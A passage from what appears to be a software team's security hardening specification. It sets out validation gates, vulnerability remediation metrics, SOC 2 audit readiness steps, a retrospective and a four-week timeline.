**Key Content**:
- Incident response playbook
- Security contact information
- Vulnerability disclosure policy
- Security review checklist
- Common vulnerabilities and fixes

---

## Part 6: Validation Gates

### Gate 1: High-Severity Remediation Complete

**Checkpoint**: After Week 2

**Validation**:
```bash
# All 8 high-severity issues fixed
npm run test:security:high

# Manual penetration testing
# - SQL injection attempts: PASS
# - XSS attempts: PASS
# - Auth bypass attempts: PASS
# - IDOR attempts: PASS
# - CSRF attempts: PASS
# - Deserialization exploits: PASS
# - Rate limiting: PASS
```

**Sign-off**: Security Lead, CTO

---

### Gate 2: Medium-Severity Remediation Complete

**Checkpoint**: After Week 3

**Validation**:
```bash
# 12+ medium-severity issues fixed (80%+)
npm run test:security:medium

# Automated security scans pass
npm audit --audit-level=moderate
# 0 vulnerabilities

npx snyk test
# 0 high or critical vulnerabilities
```

**Sign-off**: Security Lead

---

### Gate 3: Automation & Monitoring Ready

**Checkpoint**: After Week 4

**Validation**:
- [ ] CI/CD security scans configured
- [ ] Pre-commit hooks installed
- [ ] Security monitoring and alerts active
- [ ] Incident response playbook documented
- [ ] Team training completed

**Sign-off**: DevOps Lead, Security Lead

---

### Gate 4: SOC 2 Audit Ready

**Checkpoint**: Before Q2 audit

**Validation**:
- [ ] All high-severity vulnerabilities remediated
- [ ] 80%+ medium-severity vulnerabilities remediated
- [ ] Security documentation complete
- [ ] Audit trails implemented
- [ ] Access controls validated
- [ ] Encryption at rest enabled
- [ ] Monitoring and alerting operational
- [ ] Incident response plan tested

**Sign-off**: CTO, External Auditor

---

## Part 7: Success Metrics

### 7.1 Technical Metrics

**Vulnerabilities**:
- [x] High-severity: 8 → 0 (100% remediated)
- [x] Medium-severity: 15 → 3 or fewer (80%+ remediated)
- [x] CI/CD scans: 0 high/critical vulnerabilities in main branch

**Monitoring**:
- [x] Security alerts configured and tested
- [x] <5 min time-to-alert for critical events
- [x] 100% uptime for monitoring systems

### 7.2 Business Metrics

**Compliance**:
- [ ] SOC 2 Type II audit: PASSED
- [ ] Enterprise customer: Deal unblocked, closed

**Risk Reduction**:
- [ ] Estimated breach risk: High → Low
- [ ] Cyber insurance premium: Reduced by 20%+

---

## Part 8: Retrospective & Continuous Improvement

**Post-Launch** (4 weeks after completion):

**Questions**:
1. Were all high-severity vulnerabilities fixed?
2. Did we pass SOC 2 audit?
3. What surprised us during implementation?
4. What would we do differently?
5. Are our monitoring and alerting effective?

**Save to mem0**:
```
/mem0 save Security: Completed security hardening initiative. Fixed 8 high + 12 medium vulnerabilities. SOC 2 audit: PASSED.
/mem0 save Gotcha: JWT secret rotation requires coordinated deployment across all instances
/mem0 save Pattern: All security incidents logged to audit_logs table with IP, user, timestamp
/mem0 save ADR: Chose bcrypt with 12 rounds over Argon2 for password hashing (team familiarity, sufficient security)
```

---

## Summary

**This specification provides**:
- ✅ Comprehensive threat assessment
- ✅ Detailed remediation plans for 23 vulnerabilities
- ✅ 4-week implementation timeline
- ✅ Automated security scanning setup
- ✅ Monitoring and incident response procedures
- ✅ Team training and documentation
- ✅ Validation gates at each phase

**Success Criteria**:
- [ ] All high-severity vulnerabilities remediated (8/8)
- [ ] 80%+ medium-severity vulnerabilities remediated (12+/15)
- [ ] SOC 2 Type II audit passed
- [ ] Automated security scanning in CI/CD
- [ ] Security monitoring operational
- [ ] Team trained on secure coding practices

**Next Steps**:
1. **Gate 1**: Security specification review (this document)
2. **Week 1-2**: Remediate high-severity vulnerabilities
3. **Gate 2**: Validate high-severity fixes
4. **Week 3**: Remediate medium-severity vulnerabilities
5. **Gate 3**: Validate medium-severity fixes
6. **Week 4**: Automation, monitoring, documentation
7. **Gate 4**: SOC 2 audit readiness
8. **Q2**: SOC 2 Type II audit
9. **Post-audit**: Retrospective and continuous improvement

**Philosophy**: Security is not a one-time project, it's an ongoing practice. This specification establishes the foundation for continuous security improvement.
